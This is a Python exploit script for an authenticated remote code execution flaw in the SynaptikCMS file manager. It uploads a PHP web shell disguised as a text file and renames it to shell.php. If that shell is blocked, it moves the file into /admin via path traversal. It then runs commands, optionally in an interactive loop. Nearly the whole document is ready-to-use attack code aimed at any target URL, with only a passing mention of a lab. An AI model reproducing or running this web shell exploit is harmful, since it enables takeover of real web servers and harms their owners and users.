#!/usr/bin/env python3
# -*- coding: utf-8 -*-
#
#  SynaptikCMS File Manager RCE Exploit
#  CVE/Advisory : [PENDING]
#  Author       : D1n3sh (Gollapalli Dinesh Kumar Goud)
#  GitHub       : https://d1n3sh-0x3.github.io/
#  Version      : 2.0
#
#  Vulnerability: Unrestricted file upload + rename bypass in
#                 SynaptikCMS /admin/file-manager.php allows
#                 authenticated attackers to achieve RCE.
#
#  Tested on    : SynaptikCMS (local lab environment)
#  Usage        : python3 synaptik_rce.py -u https://target.com \
#                          -c "snkadm_xxx=value" [options]

import requests
import sys
import os
import re
import argparse

# ──────────────────────────────────────────────
#  ANSI colour helpers  (no external deps)
# ──────────────────────────────────────────────
R  = "\033[91m"   # red
G  = "\033[92m"   # green
Y  = "\033[93m"   # yellow
B  = "\033[94m"   # blue
C  = "\033[96m"   # cyan
W  = "\033[97m"   # white
DIM= "\033[2m"
RST= "\033[0m"

def ok(step, msg):   print(f"  {G}[✔] Step {step}{RST} {msg}")
def warn(step, msg): print(f"  {Y}[!] Step {step}{RST} {msg}")
def err(step, msg):  print(f"  {R}[✘] Step {step}{RST} {msg}")
def info(msg):       print(f"  {C}[*]{RST} {msg}")
def sep():           print(f"  {DIM}{'─'*55}{RST}")

BANNER = f"""
{R}  ███████╗██╗   ██╗███╗   ██╗ █████╗ ██████╗ ████████╗██╗██╗  ██╗{RST}
{R}  ██╔════╝╚██╗ ██╔╝████╗  ██║██╔══██╗██╔══██╗╚══██╔══╝██║██║ ██╔╝{RST}
{Y}  ███████╗ ╚████╔╝ ██╔██╗ ██║███████║██████╔╝   ██║   ██║█████╔╝ {RST}
{Y}  ╚════██║  ╚██╔╝  ██║╚██╗██║██╔══██║██╔═══╝    ██║   ██║██╔═██╗ {RST}
{G}  ███████║   ██║   ██║ ╚████║██║  ██║██║        ██║   ██║██║  ██╗{RST}
{G}  ╚══════╝   ╚═╝   ╚═╝  ╚═══╝╚═╝  ╚═╝╚═╝        ╚═╝   ╚═╝╚═╝  ╚═╝{RST}

  {W}SynaptikCMS File Manager — Authenticated RCE (Upload + Rename Bypass){RST}
  {DIM}Author : D1n3sh  |  https://d1n3sh-0x3.github.io/{RST}
"""

# ──────────────────────────────────────────────
#  Argument parser
# ──────────────────────────────────────────────
def parse_args():
    p = argparse.ArgumentParser(
        description="SynaptikCMS File Manager RCE — Authenticated Upload + Rename Bypass",
        formatter_class=argparse.RawTextHelpFormatter,
        epilog=(
            "Examples:\n"
            "  python3 synaptik_rce.py -u https://target.com -c 'snkadm_xxx=abc'\n"
            "  python3 synaptik_rce.py -u https://target.com -c 'snkadm_xxx=abc' "
            "--proxy http://127.0.0.1:8080 --cmd id\n"
            "  python3 synaptik_rce.py -u https://target.com -c 'snkadm_xxx=abc' --cleanup"
        )
    )
    p.add_argument("-u", "--url",     required=True,  help="Target base URL  (e.g. https://target.com)")
    p.add_argument("-c", "--cookie",  required=True,  help="Admin session cookie (snkadm_xxx=value)")
    p.add_argument("-f", "--file",    default="shell.txt",
                                                      help="Upload filename  [default: shell.txt]")
    p.add_argument("--shell-name",    default="shell.php",
                                                      help="Final PHP shell name  [default: shell.php]")
    p.add_argument("--temp-prefix",   default="temp_",
                                                      help="Server rename prefix  [default: temp_]")
    p.add_argument("--cmd",           default="whoami",
                                                      help="Test command after RCE  [default: whoami]")
    p.add_argument("--proxy",         default=None,   help="HTTP proxy (e.g. http://127.0.0.1:8080)")
    p.add_argument("--no-verify",     action="store_true",
                                                      help="Disable SSL verification")
    p.add_argument("--timeout",       type=int, default=15,
                                                      help="Request timeout seconds  [default: 15]")
    p.add_argument("--cleanup",       action="store_true",
                                                      help="Delete shell after successful RCE")
    p.add_argument("--interactive",   action="store_true",
                                                      help="Drop into interactive command loop on RCE")
    p.add_argument("-v", "--verbose", action="store_true",
                                                      help="Print raw response bodies")
    return p.parse_args()

# ──────────────────────────────────────────────
#  Helpers
# ──────────────────────────────────────────────
def extract_file_id(text: str):
    """Try several common patterns to pull a file_id from upload response."""
    for pat in (
        r'"id"\s*:\s*"([^"]+)"',
        r'"file_id"\s*:\s*(\d+)',
        r'file_id[=:]\s*(\d+)',
        r'\bid[=:]\s*(\d+)',
    ):
        m = re.search(pat, text, re.I)
        if m:
            return m.group(1)
    return None

def do_cleanup(session, upload_ep, shell_name, shell_from, rename_headers, args):
    """DELETE the shell from the server — good opsec for authorised tests."""
    info(f"Cleanup: removing {shell_from}/{shell_name} from server…")
    del_data = {
        "action": "delete",
        "items": f'[{{"type":"file","name":"{shell_name}"}}]',
    }
    try:
        r = session.post(upload_ep, headers=rename_headers, data=del_data,
                         timeout=args.timeout, verify=not args.no_verify)
        if r.status_code == 200:
            ok("C", f"Shell deleted ({r.status_code})")
        else:
            warn("C", f"Delete returned {r.status_code} — verify manually")
    except Exception as e:
        warn("C", f"Cleanup request failed: {e}")

def interactive_shell(session, shell_url, headers, args):
    """Minimal interactive command loop over the webshell."""
    print(f"\n  {G}[+] Dropping into interactive shell (type 'exit' to quit){RST}")
    print(f"  {DIM}Shell : {shell_url}?c=<cmd>{RST}\n")
    while True:
        try:
            cmd = input(f"  {R}$ {RST}").strip()
        except (EOFError, KeyboardInterrupt):
            print(); break
        if cmd.lower() in ("exit", "quit", "q"):
            break
        if not cmd:
            continue
        try:
            r = session.get(f"{shell_url}?c={requests.utils.quote(cmd)}",
                            headers=headers, timeout=args.timeout,
                            verify=not args.no_verify)
            print(r.text.strip() or "(no output)")
        except Exception as e:
            warn("shell", str(e))

# ──────────────────────────────────────────────
#  Main exploit chain
# ──────────────────────────────────────────────
def main():
    print(BANNER)
    args = parse_args()

    base        = args.url.rstrip("/")
    admin_url   = base + "/admin"
    files_url   = base + "/files"
    upload_ep   = admin_url + "/file-manager.php"
    shell_name  = args.shell_name
    temp_name   = args.temp_prefix + args.file

    proxies     = {"http": args.proxy, "https": args.proxy} if args.proxy else None
    php_payload = '<?php system($_GET["c"]); ?>'

    # Build a reusable session — handles cookies consistently
    sess = requests.Session()
    sess.headers.update({
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
        "Cookie": args.cookie,
    })
    if proxies:
        sess.proxies = proxies

    base_headers    = {}   # session already carries Cookie + UA
    form_headers    = {"Content-Type": "application/x-www-form-urlencoded"}

    info(f"Target   : {W}{base}{RST}")
    info(f"Endpoint : {W}{upload_ep}{RST}")
    info(f"Proxy    : {args.proxy or 'none'}")
    sep()

    # ── Step 1 — Session check ──────────────────
    info("Verifying admin session…")
    try:
        r = sess.get(upload_ep, timeout=args.timeout, allow_redirects=False,
                     verify=not args.no_verify)
        if r.status_code == 200:
            ok(1, "Session valid — file manager accessible")
        elif r.status_code in (301, 302):
            warn(1, f"Redirect detected ({r.status_code}) — session may be expired. "
                    f"Location: {r.headers.get('Location','?')}")
        else:
            warn(1, f"Unexpected status {r.status_code} — proceeding anyway")
        if args.verbose:
            print(f"{DIM}{r.text[:300]}{RST}")
    except Exception as e:
        err(1, f"Connection failed: {e}"); sys.exit(1)

    # ── Step 2 — Upload (no local file written) ─
    info(f"Uploading payload as {Y}{args.file}{RST} (no disk write)…")
    file_id = None
    try:
        upload_files = {
            "upload_files[]": (args.file, php_payload, "text/plain")
        }
        r = sess.post(upload_ep, files=upload_files, timeout=args.timeout,
                      allow_redirects=False, verify=not args.no_verify)
        if args.verbose:
            print(f"{DIM}{r.text[:400]}{RST}")

        file_id = extract_file_id(r.text)
        if file_id:
            ok(2, f"Upload OK — file_id = {G}{file_id}{RST}")
        else:
            warn(2, "file_id not found in response")
            file_id = input(f"  {Y}👉 Enter file_id manually (blank to skip finalize): {RST}").strip() or None
            if file_id:
                ok(2, f"Using manual file_id: {file_id}")
    except Exception as e:
        err(2, f"Upload failed: {e}"); sys.exit(1)

    # ── Step 3 — Finalize (stream_status) ───────
    if file_id:
        info("Finalizing upload (stream_status)…")
        try:
            r = sess.get(f"{upload_ep}?stream_status=1&file_id={file_id}",
                         timeout=args.timeout, allow_redirects=False,
                         verify=not args.no_verify)
            ok(3, f"Finalize → HTTP {r.status_code}")
        except Exception as e:
            warn(3, f"Finalize request failed: {e}")
    else:
        warn(3, "Skipping finalize (no file_id)")

    # ── Step 4 — Rename temp → shell.php ────────
    info(f"Renaming {Y}{temp_name}{RST} → {G}{shell_name}{RST}…")
    rename_data = {
        "action":        "rename",
        "item_type":     "file",
        "original_name": temp_name,
        "new_name":      shell_name,
    }
    try:
        r = sess.post(upload_ep, headers=form_headers, data=rename_data,
                      timeout=args.timeout, allow_redirects=False,
                      verify=not args.no_verify)
        ok(4, f"Rename → HTTP {r.status_code}")
        if args.verbose:
            print(f"{DIM}{r.text[:300]}{RST}")
    except Exception as e:
        err(4, f"Rename failed: {e}")

    sep()

    # ── Step 5 — RCE attempt from /files ────────
    shell_files = f"{files_url}/{shell_name}"
    info(f"Testing RCE from {C}{shell_files}?c={args.cmd}{RST}")
    rce_success = False
    shell_location = None

    try:
        r = sess.get(f"{shell_files}?c={requests.utils.quote(args.cmd)}",
                     timeout=args.timeout, allow_redirects=False,
                     verify=not args.no_verify)
        output = r.text.strip()
        if r.status_code == 200 and output and "404" not in output.lower():
            ok(5, f"RCE via {G}/files{RST} ✅")
            print(f"\n  {W}Command output:{RST}\n  {G}{output[:600]}{RST}\n")
            rce_success    = True
            shell_location = files_url
        else:
            warn(5, f"Blocked from /files (HTTP {r.status_code}) — trying /admin…")
    except Exception as e:
        warn(5, f"/files attempt failed: {e}")

    # ── Step 6 — Move to /admin if needed ───────
    if not rce_success:
        info(f"Moving {shell_name} → ../admin …")
        move_data = {
            "action":      "move",
            "items":       f'[{{"type":"file","name":"{shell_name}"}}]',
            "target_path": "../admin",
        }
        try:
            r = sess.post(upload_ep, headers=form_headers, data=move_data,
                          timeout=args.timeout, allow_redirects=False,
                          verify=not args.no_verify)
            ok(6, f"Move → HTTP {r.status_code}")
        except Exception as e:
            err(6, f"Move failed: {e}")

        shell_admin = f"{admin_url}/{shell_name}"
        info(f"Testing RCE from {C}{shell_admin}?c={args.cmd}{RST}")
        try:
            r = sess.get(f"{shell_admin}?c={requests.utils.quote(args.cmd)}",
                         timeout=args.timeout, allow_redirects=False,
                         verify=not args.no_verify)
            output = r.text.strip()
            if r.status_code == 200 and output:
                ok(7, f"RCE via {G}/admin{RST} ✅")
                print(f"\n  {W}Command output:{RST}\n  {G}{output[:600]}{RST}\n")
                rce_success    = True
                shell_location = admin_url
            else:
                err(7, f"RCE via /admin also failed (HTTP {r.status_code})")
        except Exception as e:
            err(7, f"/admin attempt failed: {e}")

    sep()

    # ── Summary ─────────────────────────────────
    if rce_success:
        final_shell = f"{shell_location}/{shell_name}"
        print(f"  {G}🔥 SHELL OBTAINED!{RST}")
        print(f"  {W}URL  :{RST} {final_shell}?c=<cmd>")
        print(f"  {W}cURL :{RST} curl '{final_shell}?c=id'\n")

        if args.interactive:
            interactive_shell(sess, final_shell, {}, args)

        if args.cleanup:
            do_cleanup(sess, upload_ep, shell_name, shell_location,
                       form_headers, args)
    else:
        print(f"  {R}💀 Exploit chain completed but no RCE confirmed.{RST}")
        print(f"  {DIM}Tips: check temp_prefix, verify file_id, try --verbose{RST}")

    print()

if __name__ == "__main__":
    main()
